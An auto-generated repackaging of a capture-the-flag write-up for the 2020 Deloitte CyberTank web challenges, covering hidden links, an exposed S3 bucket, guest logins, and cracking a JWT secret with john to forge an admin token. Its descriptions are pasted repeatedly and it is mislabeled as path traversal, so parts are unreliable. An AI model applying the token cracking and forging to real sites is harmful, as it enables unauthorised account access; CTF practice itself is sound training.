# CyberTank Website

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A9A48F16AE061CA0`
> Repository: Dvd848/CTFs
> Original path: 2020_Deloitte_CyberTank/CyberTank_Website.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_Deloitte_CyberTank/CyberTank_Website.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** 2020 Deloitte CyberTank
**Difficulty:** 

## Description

The CyberTank website is still heavily being updated as the company is still in its startup phase. There may be some leftovers from one of the recent modifications... Flag format: <REDACTED_FLAG> Let's check the website source code: There's a link commented out in the menu. Let's visit it:

## Concept

The CyberTank website is still heavily being updated as the company is still in its startup phase. There may be some leftovers from one of the recent modifications... Flag format: <REDACTED_FLAG> Let's check the website source code: There's a link commented out in the menu. Let's visit it:

## Objective

Reproduce the documented solution for CyberTank Website and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Modifications (50 points)
- Modifications (50 points) (command 2)
- To the top (50 points)
- To the top (50 points) (command 2)

## Tools

sqlmap, curl, python, file, john

## Phases

### analysis: Modifications (50 points)

The CyberTank website is still heavily being updated as the company is still in its startup phase. There may be some leftovers from one of the recent modifications... Flag format: <REDACTED_FLAG> Let's check the website source code: There's a link commented out in the menu. Let's visit it:

Documented artifact:

        
            Home
            Members
            Research -->

### analysis: Modifications (50 points) (command 2)

The CyberTank website is still heavily being updated as the company is still in its startup phase. There may be some leftovers from one of the recent modifications... Flag format: <REDACTED_FLAG> Let's check the website source code: There's a link commented out in the menu. Let's visit it:

Documented artifact:

        You found our secret hideout... <REDACTED_FLAG>

### analysis: To the top (50 points)

CyberTank's legal team has created an extensive privacy policy. It's not easy to navigate, but luckily you can easily get back to the top... or not? Flag format: <REDACTED_FLAG> If we visit the privacy policy page, we have a small icon that should take us back to the top: However, if we try to click it, it moves somewhere else. The flag can be found in the code that moves the icon as seen above: It's also possible to click the element using Javascript via the browser console.

Documented artifact:

### analysis: To the top (50 points) (command 2)

CyberTank's legal team has created an extensive privacy policy. It's not easy to navigate, but luckily you can easily get back to the top... or not? Flag format: <REDACTED_FLAG> If we visit the privacy policy page, we have a small icon that should take us back to the top: However, if we try to click it, it moves somewhere else. The flag can be found in the code that moves the icon as seen above: It's also possible to click the element using Javascript via the browser console.

```javascript
/*************************
      Scroll to Top
*************************/
  POTENZA.scrolltotop = function () {  
      var $scrolltop = $('.car-top');
	  
      $scrolltop.on('mouseover', function () {
          if (this.style.left.indexOf('30px') > -1) {
			this.style.left = ''
			this.style.right = '30px'
	      } else {
			this.style.right = '' 
			this.style.left = '30px'
		  }
          return false;
      });
	  
      $scrolltop.on('click', function () {
          $('html,body').animate({
                    scrollTop: 0
             }, 800);
          $(this).addClass("car-run");
		  setTimeout(function(){ 
			$('Congratulations, you got a flag ;) '+atob("Q1RGezE2ZGRmMWQyZDE4MDVkOWM1ZWRhM2FhM2E4M2UyOWI1fQ==")+'').appendTo($('body'))
			$('#gratz').fadeIn()
		  },600);
          setTimeout(function(){ $scrolltop.removeClass('car-run');},1000);
          return false;
      });
      $window.on('scroll', function () {   
          if($window.scrollTop() >= 200) {
              $scrolltop.addClass("show");
              $scrolltop.addClass("car-down");
             } else {
               $scrolltop.removeClass("show");
               setTimeout(function(){ $scrolltop.removeClass('car-down');},300);
            }
       });
  }
```

### analysis: To the top (50 points) (command 3)

CyberTank's legal team has created an extensive privacy policy. It's not easy to navigate, but luckily you can easily get back to the top... or not? Flag format: <REDACTED_FLAG> If we visit the privacy policy page, we have a small icon that should take us back to the top: However, if we try to click it, it moves somewhere else. The flag can be found in the code that moves the icon as seen above: It's also possible to click the element using Javascript via the browser console.

```javascript
atob("Q1RGezE2ZGRmMWQyZDE4MDVkOWM1ZWRhM2FhM2E4M2UyOWI1fQ==")
"<REDACTED_FLAG>"
```

### analysis: Content delivery (50 points)

CyberTank is ready for the cloud! By making use of a content delivery network they can now accomodate their thousands of simultaneous website users! They might have pushed too much information to the cloud though... Flag format: <REDACTED_FLAG> We see that the site uses a CDN hosted on Amazon: Let's visit the root URI: Somewhere along the way we see: Let's fetch it:

```bash
root@kali:/media/sf_CTFs/hackazon/CyberTank_Website# curl -s https://cybertank.challenge.hackazon.org/ | grep amazon | head
```

### analysis: Content delivery (50 points) (command 2)

CyberTank is ready for the cloud! By making use of a content delivery network they can now accomodate their thousands of simultaneous website users! They might have pushed too much information to the cloud though... Flag format: <REDACTED_FLAG> We see that the site uses a CDN hosted on Amazon: Let's visit the root URI: Somewhere along the way we see: Let's fetch it:

Documented artifact:

	cybertank-resources
	
	
	1000
	false
	
		css/animate.min.css
		2020-01-26T18:07:57.000Z
		"60aca30e688004a84ab7c554d257e527"
		52789
		STANDARD
	
	
		css/bootstrap.min.css
		2020-01-26T18:07:57.000Z
		"fee68c0f2f583161134a1fcb5950501d"
		140421
		STANDARD
	
	
		css/flaticon.css
		2020-01-26T18:07:57.000Z
		"73e0064fa20ac02efd8fd1d9fd93ef3a"
		5664
		STANDARD

### analysis: Content delivery (50 points) (command 3)

CyberTank is ready for the cloud! By making use of a content delivery network they can now accomodate their thousands of simultaneous website users! They might have pushed too much information to the cloud though... Flag format: <REDACTED_FLAG> We see that the site uses a CDN hosted on Amazon: Let's visit the root URI: Somewhere along the way we see: Let's fetch it:

Documented artifact:

	flag.txt
	2020-01-28T09:16:05.000Z
	"b6bc3962d8d52fb2fa3442b3ee4fe6dd"
	98
	STANDARD

### analysis: Tokens (75 points)

You can access the members area using an account that doesn't even exist? How is that even possible?! Hint: use a user id > 3 to get a flag. Flag format: <REDACTED_FLAG> The site has a login form for members: Last year's PicoCTF had a similar challenge (cereal hacker 1) where the login was guest:guest. Surprisingly, this works here too and we get the flag: According to the message, we weren't supposed to guess the password. Note that we receive the following JWT cookie when logging in:

Documented artifact:

	
		User name* 
		
	
	
		Password*

**Expected:** eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpZCI6MywidXNlcm5hbWUiOiJndWVzdCIsImFjY2Vzc19sZXZlbCI6NX0.8LOXY75j_XPYmBiIz-kA5JlMZLHJnsKCl2ap3xuUsNQ

### analysis: Tokens (75 points) (command 2)

You can access the members area using an account that doesn't even exist? How is that even possible?! Hint: use a user id > 3 to get a flag. Flag format: <REDACTED_FLAG> The site has a login form for members: Last year's PicoCTF had a similar challenge (cereal hacker 1) where the login was guest:guest. Surprisingly, this works here too and we get the flag: According to the message, we weren't supposed to guess the password. Note that we receive the following JWT cookie when logging in:

Documented artifact:
Welcome guest!
Wow. You found the JWT secret! Have a flag: <REDACTED_FLAG>

**Expected:** eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpZCI6MywidXNlcm5hbWUiOiJndWVzdCIsImFjY2Vzc19sZXZlbCI6NX0.8LOXY75j_XPYmBiIz-kA5JlMZLHJnsKCl2ap3xuUsNQ

### analysis: Members only (50 points)

CyberTank early members get special benefits. Can you get in? Flag format: <REDACTED_FLAG> We take the cookie from the guest login and try to crack the JWT token: The secret key is tank. Let's use this website to check (and modify) the token: We can change it to: The result, after signing with the secret, is: We modify the cookie in the browser and get the members flag:

```bash
root@kali:/media/sf_CTFs/hackazon/CyberTank_Website/jwt# python ../../../pico/JaWT_Scratchpad/jwt2john.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpZCI6MywidXNlcm5hbWUiOiJndWVzdCIsImFjY2Vzc19sZXZlbCI6NX0.8LOXY75j_XPYmBiIz-kA5JlMZLHJnsKCl2ap3xuUsNQ > jwt.john
root@kali:/media/sf_CTFs/hackazon/CyberTank_Website/jwt# cat jwt.john
eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpZCI6MywidXNlcm5hbWUiOiJndWVzdCIsImFjY2Vzc19sZXZlbCI6NX0#f0b39763be63fd73d8981888cfe900e4994c64b1c99ec2829766a9df1b94b0d4
root@kali:/media/sf_CTFs/hackazon/CyberTank_Website/jwt# ~/utils/john/run/john jwt.john  --wordlist=/root/utils/dictionaries/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (HMAC-SHA256 [password is key, SHA256 256/256 AVX2 8x])
Warning: OpenMP is disabled; a non-OpenMP build may be faster
Press 'q' or Ctrl-C to abort, almost any other key for status
tank             (?)
1g 0:00:00:00 DONE (2020-01-29 19:13) 3.846g/s 401723p/s 401723c/s 401723C/s 051682..tangga
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

**Expected:** eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpZCI6MSwidXNlcm5hbWUiOiJhZG1pbiIsImFjY2Vzc19sZXZlbCI6MX0.6XoD_y9eXpHbW772jNuZRbKS3e1hjeKmYgCzMfpmBtY

### analysis: Members only (50 points) (command 2)

CyberTank early members get special benefits. Can you get in? Flag format: <REDACTED_FLAG> We take the cookie from the guest login and try to crack the JWT token: The secret key is tank. Let's use this website to check (and modify) the token: We can change it to: The result, after signing with the secret, is: We modify the cookie in the browser and get the members flag:

Documented artifact:
{
  "typ": "JWT",
  "alg": "HS256"
}

{
  "id": 3,
  "username": "guest",
  "access_level": 5
}

**Expected:** eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpZCI6MSwidXNlcm5hbWUiOiJhZG1pbiIsImFjY2Vzc19sZXZlbCI6MX0.6XoD_y9eXpHbW772jNuZRbKS3e1hjeKmYgCzMfpmBtY

## Source

- Repository: `Dvd848/CTFs`
- Path: `2020_Deloitte_CyberTank/CyberTank_Website.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_Deloitte_CyberTank/CyberTank_Website.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
